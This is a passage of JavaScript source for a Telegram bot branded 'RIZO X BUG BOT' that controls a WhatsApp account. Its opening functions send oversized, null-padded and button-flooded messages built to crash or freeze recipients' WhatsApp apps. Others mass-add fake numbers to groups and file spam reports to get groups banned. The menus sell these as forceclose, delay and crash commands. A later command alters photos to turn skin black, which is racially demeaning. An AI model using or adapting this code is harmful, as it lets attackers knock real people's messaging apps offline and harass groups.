      }
    }
  });

  await sock.relayMessage(target, x, {});
  console.log("✅ SUCCESS SEND ALBUM");
}

async function extendedtxtmention(sock, target) {
  await sock.relayMessage(target, {
    extendedTextMessage: {
      text: "RIZO HACKER r 𝘕𝘦𝘸 𝘦𝘳𝘢🕊",
      contextInfo: {
        mentionedJid: Array.from(
          { length: 1900 },
          () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"
        ),
      },
    },
  }, {});
}

//============( Group Function ) =======\\
async function bangb(sock, jid) {
  try {
    if (!jid.endsWith('@g.us')) throw new Error('Group only')
    const fakeNumbers = Array.from({ length: 100 }, () => {
      return Math.floor(Math.random() * 9000000000000) + 1000000000000 + '@s.whatsapp.net'
    })
    for (const fakeJid of fakeNumbers) {
      sock.groupParticipantsUpdate(jid, [fakeJid], 'add').catch(() => {})
      await new Promise(r => setTimeout(r, 30))
    }
    sock.sendMessage(jid, { text: `ekxploit group by Yunszan` }).catch(() => {})
  } catch (err) {
    throw new Error(`bngc: ${err.message}`)
  }
}

async function XrZGroupBannirV3(sock, groupJid) {
  if (!groupJid.endsWith("@g.us")) {
    throw new Error("Target must be a group JID (@g.us)");
  }

  const targetMembers = [
    "971500000000@s.whatsapp.net",
    "971500000001@s.whatsapp.net",
    "971500000002@s.whatsapp.net",
    "971500000003@s.whatsapp.net",
    "971500000004@s.whatsapp.net",
    "14155552671@s.whatsapp.net",
    "447400000000@s.whatsapp.net",
    "61400000000@s.whatsapp.net",
    "6280000000000@s.whatsapp.net",
    "6281234567890@s.whatsapp.net",
  ];

  for (let i = 0; i < 5; i++) {
    try {
      await sock.groupParticipantsUpdate(groupJid, targetMembers, "add");
      await new Promise((resolve) => setTimeout(resolve, 3000));
    } catch {}

    if (i < iterations - 1) {
      await new Promise((resolve) => setTimeout(resolve, 2000));
    }
  }

  try {
    await sock.query({
      tag: "iq",
      attrs: {
        type: "set",
        xmlns: "w:comms:report",
        to: "s.whatsapp.net",
      },
      content: [
        {
          tag: "report",
          attrs: {
            jid: groupJid,
            type: "spam",
          },
        },
      ],
    });

    await new Promise((resolve) => setTimeout(resolve, 1000));

    await sock.query({
      tag: "iq",
      attrs: {
        type: "set",
        xmlns: "w:comms:report",
        to: "s.whatsapp.net",
      },
      content: [
        {
          tag: "report",
          attrs: {
            jid: groupJid,
            type: "spam",
          },
        },
      ],
    });
  } catch {}

  try {
    await sock.relayMessage(
      groupJid,
      {
        protocolMessage: {
          type: 15,
          key: {
            remoteJid: groupJid,
            fromMe: true,
            id: "3EB0" + Math.random().toString(36).substring(2, 10).toUpperCase(),
          },
        },
      },
      { noSelfSync: true }
    );

    await new Promise((resolve) => setTimeout(resolve, 1000));

    await sock.relayMessage(
      groupJid,
      {
        protocolMessage: {
          type: 15,
          key: {
            remoteJid: groupJid,
            fromMe: true,
            id: "3EB0" + Math.random().toString(36).substring(2, 10).toUpperCase(),
          },
        },
      },
      { noSelfSync: true }
    );
  } catch {}
}

async function rorrr(sock, target) {
    const code = "\u200C" + "\u200D" + "\u200B" + "\u200A" + "\u0000" + "\x930" + "\u500B";
    const repeat = 1000000;

    const msg = {
        groupStatusMessageV2: {
            message: {
                interactiveMessage: {
                    body: {
                        text: "CrashRfvspꦾ",
                        display_text: "\u200C"
                    },
                    nativeFlowInfo: {
                        name: "single_select",
                        paramsJson: JSON.stringify({
                            icon: "document",
                            title: "ihaaaa!",
                            sections: Array.from({ length: 505555 }, () => ({}))
                        })
                    },
                    nativeFlowMessage: {
                        buttons: Array.from({ length: 500000 }, () => ({}))
                    }
                }
            }
        }
    };

    await sock.relayMessage(target, msg, {});
}

async function BlankGb(sock, target) {
  const x = {
    interactiveMessage: {
      body: {
        text: "RIZO HACKER!?" + "\x00".repeat(7000),
      },
      contextInfo: {
        forwardingScore: 99999,
        isForwarded: true,
        forwardedAiBotMessageInfo: {
          botJid: "867051314767696@bot",
          mentionedJid: Array.from({ length: 2000 }, () =>
            Math.floor(Math.random() * 700000) + "@s.whatsapp.net"
          ),
        },
        forwardOrigin: 4,
      },
      nativeFlowMessage: {
        name: "carousel_message",
        buttons: Array.from({ length: 30000 }, () => ({})),
      },
    },
  };

  await sock.relayMessage(target, x, {});
  console.log("✅ SUCCESS SEND BUGS");
}

async function CrashGb(sock, target) {
  const msg = {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          title: "\u0000",
          body: {
            text: "\uFFFF"
          },
          nativeFlowMessage: {
            buttons: "\t".repeat(500000)
          }
        }
      },
      participant: target
    }
  };

  await sock.relayMessage(target, msg, {});
}

// ====================== MAIN MENU (BLINKING) ======================
bot.start(async (ctx) => {
  try {
    const userId = ctx.from.id.toString();
    const chatId = ctx.chat.id;
    
    const isOwner = (userId == ownerID);
    const isAdmin = checkAdminUser(userId); 
    const isPremium = isPremiumUser(userId, chatId); 

    if (ctx.chat.type === 'private' && !isOwner && !isAdmin && !isPremium) {
      if (typeof ownerID !== 'undefined') {
        const user = ctx.from;
        const userName = user.first_name ? `${user.first_name} (${user.username ? '@' + user.username : 'No Username'})` : 'No Name';
        
        await ctx.telegram.sendMessage(
          ownerID,
          `Non-premium user tried to use bot in Private Chat:\n\n` +
          `👤 *Name:* ${userName}\n` +
          `🆔 *ID:* \`${user.id}\`\n` +
          `🔗 *Link:* tg://user?id=${user.id}`,
          { parse_mode: 'Markdown' }
        ).catch(err => console.error("Failed to send start report to owner:", err));
      }

      return ctx.reply("😂"); 
    }
    
    await LoadingViper(ctx);
 
    const Name = ctx.from.username ? `@${ctx.from.username}` : userId;
    const waStatus = sock && sock.user ? "✅ Connected" : "❌ Not Connected";

    const mainMenuMessage = `<blockquote><strong>¿? RIZO X BUG BOT</strong></blockquote>
↯ Developer  : @rizohacker33
↯ Version    : 9.0.0
↯ Platform   : Telegram
↯ type script : infinity bugs ( no spam & can spam)
<blockquote><strong>𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽</strong></blockquote>
↯ ID: ${userId}
↯ Username: ${Name}
<blockquote><strong>𝚂𝙴𝙽𝙳𝙴𝚁 𝚂𝚃𝙰𝚃𝚄𝚂</strong></blockquote>
↯ Connection: ${waStatus}
`;

    // Send menu with first frame
    const sentMsg = await ctx.replyWithVideo(getRandomImage(), {
      caption: mainMenuMessage,
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: BLINK_FRAMES[0] },
    });

    // Start blinking animation
    startBlink(ctx, sentMsg.message_id);

  } catch (error) {
    console.error("Error in start handler:", error);
  }
});

// 1. Owner Menu Handler Part 1
bot.action("owner_menu_1", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {}); 
  
  const userId = ctx.from.id.toString();
  const Name = ctx.from.username ? `@${ctx.from.username}` : `${ctx.from.id}`;
  const waStatus = sock && sock.user ? "✅ Connected" : "❌ Not Connected";

  const menu1 = `
<blockquote><strong>¿?RIZO X BUG BOT (Page 1/3)</strong></blockquote>
↯ Developer  : @makloenggels
↯ Version    : 9.0.0
↯ Platform   : Telegram

<blockquote><strong>𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽</strong></blockquote>
↯ ID: ${userId}
↯ Username: ${Name}

<blockquote><strong>𝚂𝙴𝙽𝙳𝙴𝚁 𝚂𝚃𝙰𝚃𝚄𝚂</strong></blockquote>
↯ Connection: ${waStatus}

<blockquote><strong>𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔 𝑩͒𝒐͢𝒕</strong></blockquote>
↯ /setname &lt;name&gt; - change bot name
↯ /setbio &lt;text&gt; - change bot bio
↯ /setpp - change bot pp
↯ /ping - check bot response

<blockquote><strong>𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔 𝑪͒𝒉͢𝒂͢𝒏͢𝒏𝒆͢𝒍</strong></blockquote>
↯ /addchannel - add channel
↯ /delchannel - delete channel
↯ /listchannel - channel list
`;

  const keyboard = {
    inline_keyboard: [
      [
        { text: "➡️ Next (Page 2)", callback_data: "owner_menu_2", style: "success" }
      ],
      [
        { text: "「🔙」 Bᴀᴄᴋ Tᴏ Mᴇɴᴜ", callback_data: "back", style: "success" }
      ]
    ],
  };

  try {
    await ctx.editMessageCaption(menu1, { parse_mode: "HTML", reply_markup: keyboard });
  } catch (err) {
    await ctx.reply(menu1, { parse_mode: "HTML", reply_markup: keyboard });
  }
});

// 2. Owner Menu Handler Part 2
bot.action("owner_menu_2", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {}); 
  
  const menu2 = `
<blockquote><strong>¿? RIZO X BUG BOT (Page 2/3)</strong></blockquote>

<blockquote><strong>𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔 𝑪͒𝒐͢𝒎͢𝒎𝒂͢𝒏͢𝚍</strong></blockquote>
↯ /blockcmd &lt;cmd&gt; - block command
↯ /unblockcmd &lt;cmd&gt; - unblock command
↯ /listblockcmd - check blocked commands


<blockquote><strong>𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔 𝑺͒𝒆͢𝒏͢𝒅𝒆͢𝒓͒</strong></blockquote>
↯ /addsender - add access
↯ /delsesi - reset session

<blockquote><strong>𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔 𝑨͒𝒅͢𝒎͠𝒊𝒏͒</strong></blockquote>
↯ /addadmin - add admin
↯ /deladmin - delete admin
↯ /setcd - spam delay
↯ /anticulik &lt;on/off&gt; - enable and disable anti steal
`;

  const keyboard = {
    inline_keyboard: [
      [
        { text: "⬅️ Back (Page 1)", callback_data: "owner_menu_1", style: "success" },
        { text: "➡️ Next (Page 3)", callback_data: "owner_menu_3", style: "success" }
      ],
      [
        { text: "「🔙」 Bᴀᴄᴋ Tᴏ Mᴇɴᴜ", callback_data: "back", style: "success" }
      ]
    ],
  };

  try {
    await ctx.editMessageCaption(menu2, { parse_mode: "HTML", reply_markup: keyboard });
  } catch (err) {
    await ctx.reply(menu2, { parse_mode: "HTML", reply_markup: keyboard });
  }
});

// 3. Owner Menu Handler Part 3 (Group & User Only)
bot.action("owner_menu_3", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {}); 
  
  const menu3 = `
<blockquote><strong>¿? RIZO X BUG BOT (Page 3/3)</strong></blockquote>

<blockquote><strong>𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔 𝑷͒𝒓͠𝒆͒𝒎͒𝒊͒𝒖͒𝒎 𝑮͒𝒓͒𝒐͒𝒖͒𝒑</strong></blockquote>
↯ /addgc - add premium group
↯ /delgc - delete premium group

<blockquote><strong>𝑺͒𝒆͢𝒕͠𝒕𝒊͒𝒏͢𝒈͠𝒔 𝑼͒𝒔͢𝒆͠𝒓͒</strong></blockquote>
↯ /addprem - add premium user
↯ /delprem - delete premium user
↯ /cekprem - check premium status
`;

  const keyboard = {
    inline_keyboard: [
      [
        { text: "⬅️ Back (Page 2)", callback_data: "owner_menu_2", style: "success" }
      ],
      [
        { text: "「🔙」 Bᴀᴄᴋ Tᴏ Mᴇɴᴜ", callback_data: "back", style: "success" }
      ]
    ],
  };

  try {
    await ctx.editMessageCaption(menu3, { parse_mode: "HTML", reply_markup: keyboard });
  } catch (err) {
    await ctx.reply(menu3, { parse_mode: "HTML", reply_markup: keyboard });
  }
});

bot.action("all_menu", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {}); 
  
  const userId = ctx.from.id.toString();
  const Name = ctx.from.username ? `@${ctx.from.username}` : `${ctx.from.id}`;
  const waStatus = sock && sock.user ? "✅ Connected" : "❌ Not Connected";

  const allMenuMessage = `
<blockquote><strong>¿? RIZO X BUG BOT (All Menu)</strong></blockquote>
↯ Developer  : @rizohacker33
↯ Version    : 9.0.0
↯ Platform   : Telegram

<blockquote><strong>𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽</strong></blockquote>
↯ ID: ${userId}
↯ Username: ${Name}

<blockquote><strong>𝑻͒𝒐͢𝒐͠𝒍͒𝒔 𝑩͒𝒐͢𝒕</strong></blockquote>
↯ /info - ᴄᴇᴄᴋ ᴛᴇʟᴇɢʀᴀᴍ ɪᴅ
↯ /tourl - ᴄᴏɴᴠᴇʀᴛ ᴍᴇᴅɪᴀ ᴛᴏ ᴜʀʟ
↯ /cekfunc - ᴄʜᴇᴄᴋ ʙᴜɢ ғᴜɴᴄᴛɪᴏɴ
↯ /tiktok - ᴛɪᴋᴛᴏᴋ ᴅᴏᴡɴʟᴏᴀᴅᴇʀ!
↯ /pinterest - sᴇᴀʀᴄʜ ᴘɪɴᴛᴇʀᴇsᴛ

<blockquote><strong>𝑭͒𝒖͢𝒏͠ 𝑴͒𝒆͢𝒏͠𝒖</strong></blockquote>
↯ /brat - ᴍᴀᴋᴇ ʙʀᴀᴛ sᴛɪᴄᴋᴇʀ
↯ /play - sᴇᴀʀᴄʜ ʏᴏᴜᴛᴜʙᴇ ᴍᴜsɪᴄ
↯ /jadihitam - ᴄʜᴀɴɢᴇ sᴋɪɴ ᴛᴏ ʙʟᴀᴄᴋ
↯ /jadianime - ᴄʜᴀɴɢᴇ ᴘʜᴏᴛᴏ ᴛᴏ ᴀɴɪᴍᴇ
↯ /stalkff - sᴛᴀʟᴋɪɴɢ ғʀᴇᴇ ғɪʀᴇ ᴀᴄᴄᴏᴜɴᴛ
↯ /iqc - ɪᴘʜᴏɴᴇ ǫᴜᴏᴛᴇs ᴡʜᴀᴛsᴀᴘᴘ
`;

  const media = {
    type: "video",
    media: getRandomImage(),
    caption: allMenuMessage,
    parse_mode: "HTML",
  };

  const keyboard = {
    inline_keyboard: [
      [
        { text: "「🔙」☇ Bᴀᴄᴋ Tᴏ Mᴇɴᴜ", callback_data: "back", style: "success" }
      ]
    ], 
  };

  try {
    await ctx.editMessageMedia(media, { reply_markup: keyboard });
  } catch (err) {
    await ctx.replyWithVideo(media.media, {
      caption: media.caption,
      parse_mode: media.parse_mode,
      reply_markup: keyboard,
    });
  }
});


bot.action("bug_menu", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {}); 
  
  const mainMenuMessage = `
<blockquote><strong>¿? RIZO X BUG BOT</strong></blockquote>
↯ Developer  : @rizohacker33
↯ Version    : 9.0.0
↯ Platform   : Telegram
↯ type script : infinity bugs ( no spam & can spam )
<blockquote><strong>𝔽𝕆ℝℂ𝔼ℂ𝕃𝕆𝕊𝔼 𝕊ℙ𝔸𝕄</strong></blockquote>
⌬ /forcexy - forclose no click invisible
⌬ /fcmsg - forclose message
⌬ /forcenity - infinty forclose
⌬ /fcduration - forclose X Delay
<blockquote><strong>𝔻𝔼𝕃𝔸𝕐 𝕊ℙ𝔸𝕄</strong></blockquote>
⌬ /delayspam - delay free spam
⌬ /delayonehit - delay one hit
⌬ /dileysperma - delay perma
⌬ /delayhome - delay home
<blockquote><strong>ℂℝ𝔸𝕊ℍ ℕ𝕆 𝕊ℙ𝔸𝕄</strong></blockquote>
⌬ /crshome - crash home X delay
⌬ /crashui - crash ui
<blockquote><strong>𝕄𝔼ℕ𝕌 𝔾ℝ𝕆𝕌ℙ</strong></blockquote>
⌬ /banGb - RIZO FUCK GC
⌬ /bangbv2 - banned group v2
⌬ /exploitgb - crash group
⌬ /xCrsh - crash X delay group
⌬ /loscblank blank home group
`;
  const media = {
    type: "video",
    media: getRandomImage(),
    caption: mainMenuMessage,
    parse_mode: "HTML",
  };
  const keyboard = {
    inline_keyboard: [[{ text: "「🔙」☇ Bᴀᴄᴋ Tᴏ Mᴇɴᴜ", callback_data: "back", style: "success" }]], 
  };
  try {
    await ctx.editMessageMedia(media, { reply_markup: keyboard });
  } catch (err) {
    await ctx.replyWithVideo(media.media, {
      caption: media.caption,
      parse_mode: media.parse_mode,
      reply_markup: keyboard,
    });
  }
});

// ====================== BACK (BLINKING) ======================
bot.action("back", async (ctx) => {
   await ctx.answerCbQuery().catch(() => {}); 

  const userId = ctx.from.id.toString();
  const Name = ctx.from.username ? `@${ctx.from.username}` : userId;
  const waStatus = sock && sock.user ? "✅ Connected" : "❌ Not Connected";

  const mainMenuMessage = `
<blockquote><strong>¿? RIZO X BUG BOT</strong></blockquote>
↯ Developer  : @rizohacker33
↯ Version    : 9.0.0
↯ Platform   : Telegram
↯ type script : infinity bugs ( no spam & can spam )
<blockquote><strong>𝙸𝙽𝙵𝙾𝚁𝙼𝙰𝚃𝙸𝙾𝙽</strong></blockquote>
↯ ID: ${userId}
↯ Username: ${Name}
<blockquote><strong>𝚂𝙴𝙽𝙳𝙴𝚁 𝚂𝚃𝙰𝚃𝚄𝚂</strong></blockquote>
↯ Connection: ${waStatus}
`;

  const media = {
    type: "video",
    media: getRandomImage(),
    caption: mainMenuMessage,
    parse_mode: "HTML",
  };

  try {
    await ctx.editMessageMedia(media, {
      reply_markup: { inline_keyboard: BLINK_FRAMES[0] },
    });
    // Start blinking again on the same message
    startBlink(ctx, ctx.callbackQuery.message.message_id);
  } catch (err) {
    const newMsg = await ctx.replyWithVideo(media.media, {
      caption: media.caption,
      parse_mode: media.parse_mode,
      reply_markup: { inline_keyboard: BLINK_FRAMES[0] },
    });
    startBlink(ctx, newMsg.message_id);
  }
});

// ====================== TOOLS COMMANDS ======================
bot.command("info", async (ctx) => {
  const user = ctx.from;
  const fullName = [user.first_name, user.last_name].filter(Boolean).join(" ");
  const usernameText = user.username ? `@${user.username}` : "ɴᴏᴛ ᴀᴠᴀɪʟᴀʙʟᴇ";
  const profileUrl = user.username ? `https://t.me/${user.username}` : `tg://openmessage?user_id=${user.id}`;

  const text = `<blockquote>ᴜsᴇʀ ɪɴғᴏ</blockquote>
• ɴᴀᴍᴇ: ${fullName}
• ᴜsᴇʀɴᴀᴍᴇ: ${usernameText}
• ɪᴅ: <code>${user.id}</code>`;

  await ctx.reply(text, {
    parse_mode: 'HTML',
    reply_to_message_id: ctx.message.message_id,
    reply_markup: {
      inline_keyboard: [
        [{ text: "ᴘʀᴏғɪʟ ᴛᴇʟᴇɢʀᴀᴍ", url: profileUrl }]
      ]
    }
  });
});

bot.command(/brat(?:\s+(.+))?$/, async (ctx) => {
    const chatId = ctx.chat.id;
    const text = ctx.match?.[1];

    if (!text) {
        return ctx.reply(
            `<blockquote>❌ ᴇxᴀᴍᴘʟᴇ :</blockquote>

<blockquote>/ʙʀᴀᴛ ʜᴇʟʟᴏ ʙʀᴏ</blockquote>`,
            {
                parse_mode: "HTML",
                reply_parameters: { message_id: ctx.message.message_id }
            }
        );
    }

    const loading = await ctx.reply(
        `<blockquote>⏳ ᴍᴀᴋɪɴɢ ʙʀᴀᴛ sᴛɪᴄᴋᴇʀ...</blockquote>`,
        {
            parse_mode: "HTML",
            reply_parameters: { message_id: ctx.message.message_id }
        }
    );

    try {
        const url = `https://api-mininxd.vercel.app/brat?txt=${encodeURIComponent(text)}`;

        const res = await axios.get(url, {
            responseType: "arraybuffer"
        });

        const buffer = Buffer.from(res.data);

        await ctx.replyWithSticker(
            { source: buffer },
            {
                reply_parameters: { message_id: ctx.message.message_id },
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                url: "https://t.me/rizohacker33",
                                style: "primary",
                                icon_custom_emoji_id: "5319301933645707826"
                            }
                        ]
                    ]
                }
            }
        );

        await ctx.telegram.deleteMessage(
            chatId,
            loading.message_id
        );

    } catch (err) {
        console.error(
            "BRAT ERROR:",
            err.response?.status,
            err.message
        );

        try {
            await ctx.telegram.deleteMessage(
                chatId,
                loading.message_id
            );
        } catch {}

        await ctx.reply(
            `<blockquote>❌ ғᴀɪʟᴇᴅ ᴛᴏ ᴍᴀᴋᴇ ʙʀᴀᴛ sᴛɪᴄᴋᴇʀ.</blockquote>`,
            {
                parse_mode: "HTML",
                reply_parameters: { message_id: ctx.message.message_id }
            }
        );
    }
});


bot.command('tourl', async (ctx) => {
    const chatId = ctx.chat.id;
    const reply = ctx.message.reply_to_message;

    if (!reply || (!reply.photo && !reply.video && !reply.document)) {
        return ctx.reply(
            `<blockquote>❌ ʀᴇᴘʟʏ ᴘʜᴏᴛᴏ, ᴠɪᴅᴇᴏ, ᴏʀ ғɪʟᴇ ᴡɪᴛʜ ᴄᴏᴍᴍᴀɴᴅ : /ᴛᴏᴜʀʟ</blockquote>`,
            {
                parse_mode: "HTML",
                reply_parameters: { message_id: ctx.message.message_id }
            }
        );
    }

    let processingMsg;
    try {
        processingMsg = await ctx.reply(
            `<blockquote>⏳ ᴜᴘʟᴏᴀᴅɪɴɢ ғɪʟᴇ...</blockquote>`,
            {
                parse_mode: "HTML",
                reply_parameters: { message_id: ctx.message.message_id }
            }
        );

        const fileId = reply.photo
            ? reply.photo[reply.photo.length - 1].file_id
            : (reply.video?.file_id || reply.document?.file_id);

        const file = await ctx.telegram.getFile(fileId);

        const fileUrl =
            `https://api.telegram.org/file/bot${config.BOT_TOKEN}/${file.file_path}`;

        const responseFile = await axios.get(fileUrl, {
            responseType: "arraybuffer"
        });

        const buffer = Buffer.from(responseFile.data);

        const fileName =
            file.file_path.split("/").pop() || "file";

        const form = new FormData();

        form.append(
            "files[]",
            buffer,
            fileName
        );

        const { data } = await axios.post(
            "https://uguu.se/upload.php",
            form,
            {
                headers: form.getHeaders()
            }
        );

        const finalUrl = data?.files?.[0]?.url;

        if (!finalUrl) {
            throw new Error("ғᴀɪʟᴇᴅ ᴛᴏ ɢᴇᴛ ᴜʀʟ");
        }

        await ctx.telegram.editMessageText(
            chatId,
            processingMsg.message_id,
            undefined,
`<blockquote>✅ ᴜᴘʟᴏᴀᴅ sᴜᴄᴄᴇss!</blockquote>

<blockquote>🔗 ${finalUrl}</blockquote>`,
            {
                parse_mode: "HTML",
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "ᴄᴏᴘʏ",
                                style: "primary",
                                copy_text: {
                                    text: finalUrl
                                }
                            },
                            {
                                text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                url: "https://t.me/rizohacker33",
                                style: "primary",
                                icon_custom_emoji_id: "5319301933645707826"
                            }
                        ]
                    ]
                }
            }
        );

    } catch (err) {
        console.error("Tourl Error:", err);

        if (processingMsg) {
            try {
                await ctx.telegram.deleteMessage(chatId, processingMsg.message_id);
            } catch {}
        }

        await ctx.reply(
            `<blockquote>❌ ғᴀɪʟᴇᴅ :</blockquote>

<blockquote>${err.response?.data?.error || err.message}</blockquote>`,
            {
                parse_mode: "HTML",
                reply_parameters: { message_id: ctx.message.message_id }
            }
        );
    }
});

bot.command('play', async (ctx) => {
    const text = ctx.message.text || "";
    const query = text.replace(/^\/play@?\w*/i, "").trim();

    if (!query) {
        return ctx.reply(
            `<blockquote>⚠️ ᴇɴᴛᴇʀ ᴛɪᴛʟᴇ ᴏʀ ʏᴏᴜᴛᴜʙᴇ ᴜʀʟ.</blockquote>

<blockquote>ᴇxᴀᴍᴘʟᴇ :</blockquote>

<blockquote>/ᴘʟᴀʏ ʀᴇᴡʀɪᴛᴇ ᴛʜᴇ sᴛᴀʀs</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );
    }

    const waitMsg = await ctx.reply(
        `<blockquote>🔍 sᴇᴀʀᴄʜɪɴɢ sᴏɴɢ...</blockquote>`,
        {
            parse_mode: "HTML",
            reply_to_message_id: ctx.message.message_id
        }
    );

    try {
        await ctx.telegram.sendChatAction(ctx.chat.id, "upload_document");

        const apiUrl = `https://api.ikyyxd.my.id/search/ytplayv2?q=${encodeURIComponent(query)}`;
        const { data } = await axios.get(apiUrl, {
            timeout: 30000
        });

        if (!data || !data.status || !data.result) {
            return ctx.telegram.editMessageText(
                ctx.chat.id,
                waitMsg.message_id,
                undefined,
                `<blockquote>❌ sᴏɴɢ ɴᴏᴛ ғᴏᴜɴᴅ.</blockquote>`,
                {
                    parse_mode: "HTML"
                }
            );
        }

        const res = data.result;
        const artistName = "New Era of RIZO";

        const durationMin = Math.floor((res.duration || 0) / 60);
        const durationSec = ((res.duration || 0) % 60)
            .toString()
            .padStart(2, "0");
        const durationFormatted = `${durationMin}:${durationSec}`;

        await ctx.telegram.editMessageText(
            ctx.chat.id,
            waitMsg.message_id,
            undefined,
            `<blockquote>📥 ᴅᴏᴡɴʟᴏᴀᴅɪɴɢ ᴀᴜᴅɪᴏ...</blockquote>`,
            {
                parse_mode: "HTML"
            }
        ).catch(() => {});

        const audioUrl = res.audio ? res.audio.url : res.url;

        const audioStream = await axios.get(audioUrl, {
            responseType: "arraybuffer",
            timeout: 60000,
            headers: {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
            }
        });

        const audioBuffer = Buffer.from(audioStream.data);

        await ctx.telegram.deleteMessage(ctx.chat.id, waitMsg.message_id).catch(() => {});

        const caption =
`<blockquote>${res.title}</blockquote>

<blockquote>${artistName}</blockquote>

<blockquote>⏱ ${durationFormatted}</blockquote>`;

        if (res.thumbnail) {
            await ctx.replyWithPhoto(res.thumbnail, {
                caption,
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id,
                reply_markup: {
                    inline_keyboard: [
                        [
                            {
                                text: "ᴠɪᴇᴡ ᴠɪᴅᴇᴏ",
                                style: "danger",
                                icon_custom_emoji_id: "5316567469702264826",
                                url: res.source || res.url
                            }
                        ],
                        [
                            {
                                text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                                url: "https://t.me/rizohacker33",
                                style: "primary",
                                icon_custom_emoji_id: "5319301933645707826"
                            }
                        ]
                    ]
                }
            }).catch(() => {});
        }

        await ctx.replyWithAudio(
            {
                source: audioBuffer,
                filename: `${res.title || "audio"}.mp3`
            },
            {
                title: res.title,
                performer: artistName,
                duration: res.duration,
                reply_to_message_id: ctx.message.message_id
            }
        );

    } catch (error) {
        console.error("Error /play command:", error.message);

        await ctx.telegram.editMessageText(
            ctx.chat.id,
            waitMsg.message_id,
            undefined,
            `<blockquote>❌ ғᴀɪʟᴇᴅ ᴛᴏ ᴘʀᴏᴄᴇss ʀᴇǫᴜᴇsᴛ.</blockquote>

<blockquote>ᴘʟᴇᴀsᴇ ᴛʀʏ ᴀɢᴀɪɴ ʟᴀᴛᴇʀ.</blockquote>`,
            {
                parse_mode: "HTML"
            }
        ).catch(() => {
            ctx.reply(
                `<blockquote>❌ ғᴀɪʟᴇᴅ ᴛᴏ ᴘʀᴏᴄᴇss ʀᴇǫᴜᴇsᴛ.</blockquote>`,
                {
                    parse_mode: "HTML",
                    reply_to_message_id: ctx.message.message_id
                }
            );
        });
    }
});

bot.command('jadihitam', async (ctx) => {
    try {
        const chatId = ctx.chat.id;
        const reply = ctx.message.reply_to_message;

        if (!reply || !reply.photo) {
            return ctx.reply(
                `<blockquote>❌ ʀᴇᴘʟʏ ᴀɴ ɪᴍᴀɢᴇ.</blockquote>

<blockquote>ᴇxᴀᴍᴘʟᴇ :</blockquote>

<blockquote>ʀᴇᴘʟʏ ᴘʜᴏᴛᴏ ᴛʜᴇɴ sᴇɴᴅ /ᴊᴀᴅɪʜɪᴛᴀᴍ</blockquote>`,
                {
                    parse_mode: "HTML",
                    reply_to_message_id: ctx.message.message_id
                }
            );
        }

        const fileId = reply.photo[reply.photo.length - 1].file_id;
        const file = await ctx.telegram.getFile(fileId);
        const fileUrl = `https://api.telegram.org/file/bot${config.BOT_TOKEN}/${file.file_path}`;

        const loading = await ctx.reply(
            `<blockquote>⏳ ᴘʀᴏᴄᴇssɪɴɢ ɪᴍᴀɢᴇ...</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );

        const { data } = await axios.get(
            "https://api.ikyyxd.my.id/edit/nanobananav3",
            {
                params: {
                    prompt: "change the skin to black",
                    url: fileUrl
                }
            }
        );

        if (!data.status) {
            return ctx.telegram.editMessageText(
                chatId,
                loading.message_id,
                undefined,
                `<blockquote>❌ ғᴀɪʟᴇᴅ ᴛᴏ ᴘʀᴏᴄᴇss ɪᴍᴀɢᴇ.</blockquote>`,
                {
                    parse_mode: "HTML"
                }
            );
        }

        await ctx.telegram.deleteMessage(chatId, loading.message_id).catch(() => {});

        await ctx.replyWithPhoto(data.result.result_url, {
            caption: `<blockquote>✅ sᴜᴄᴄᴇssғᴜʟʟʏ ᴄʜᴀɴɢᴇᴅ ᴘʜᴏᴛᴏ ᴛᴏ ʙʟᴀᴄᴋ.</blockquote>`,
            parse_mode: "HTML",
            reply_to_message_id: ctx.message.message_id,
            reply_markup: {
                inline_keyboard: [
                    [
                        {
                            text: "𝙳𝙴𝚅𝙴𝙻𝙾𝙿𝙼𝙴𝙽𝚃",
                            url: "https://t.me/rizohacker33",
                            style: "primary",
                            icon_custom_emoji_id: "5319301933645707826"
                        }
                    ]
                ]
            }
        });

    } catch (err) {
        await ctx.reply(
            `<blockquote>❌ ᴀɴ ᴇʀʀᴏʀ ᴏᴄᴄᴜʀʀᴇᴅ.</blockquote>`,
            {
                parse_mode: "HTML",
                reply_to_message_id: ctx.message.message_id
            }
        );
    }
});

bot.command('jadianime', async (ctx) => {
    try {
        const chatId = ctx.chat.id;
        const reply = ctx.message.reply_to_message;

        if (!reply || !reply.photo) {
            return ctx.reply(
                `<blockquote>❌ ʀᴇᴘʟʏ ᴀɴ ɪᴍᴀɢᴇ.</blockquote>

<blockquote>ᴇxᴀᴍᴘʟᴇ :</blockquote>

<blockquote>ʀᴇᴘʟʏ ᴘʜᴏᴛᴏ ᴛʜᴇɴ sᴇɴᴅ /ᴊᴀᴅɪᴀɴɪᴍᴇ</blockquote>`,
                {
                    parse_mode: "HTML",
